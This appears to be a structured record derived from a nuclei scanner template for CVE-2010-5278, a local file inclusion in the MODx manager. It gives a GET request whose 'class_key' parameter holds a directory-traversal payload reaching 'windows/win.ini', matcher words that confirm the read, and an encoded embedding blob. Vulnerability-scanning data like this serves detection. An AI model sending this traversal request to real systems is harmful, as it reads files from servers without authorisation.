# Slot: bea1ed4d7f56e4ed
## Domain
security/nuclei/medium

## Invariant
MODx manager - Local File Inclusion

## Context
tags: cve, cve2010, lfi, edb, packetstorm, modx, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-5278.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/manager/controllers/default/resource/tvs.php?class_key=../../../../../../../../../../windows/win.ini%00']

## Gate
- word part=body values=['bit app support', 'fonts', 'extensions'] cond=and
- status part=body values=[200] cond=or

## Embedding
5+0F+Rvx/w34/QQADf4H//MWC/UHAgb99gr79gTHDfv++A/6+wHvAAUIBAf17QwCDgMa7PwMA/oV/v8H/QrQFQ0N9/j0BukNAx0LBAoA9Pjv9wPvBgoPGBL7/f8S++0ADwvtf+j16f4ZBe74Bw0L9RjkE+b7AwAGAQAS/w4IDREHEwAN+vgK+AL+DwD9BPH1/wzvAPXj6hHlBgYEGwXxGRHwAC3s4ewf+vrw+wf08fbyEfcIBf0HD/349/n0B+gC//0X+vroAOErEQ8Wy/fu7Af//AARDuL//BEd/PQK7JcL+Pzp5AYI8w0XAP/kAfsW+fkQ9/PcEA/4MwEM6AsWEOD9+/sbERb0/AfoCf0P/xv2+Az4BRbq9fz9BQT6+u8O/gTnHuwCGQb3+AD9C/kAEAMJAvUE7gEYCv7/8fwR/qYHG/z8BADq7QUK+/D8+RILCg/t+Ag9/wUY8BH3CAQPCwIF+w4JCP3yGNv+8ur6/wH5AwH1ABsLDOL0ERn1FAjr

## Metadata
- source: marked
- severity: medium
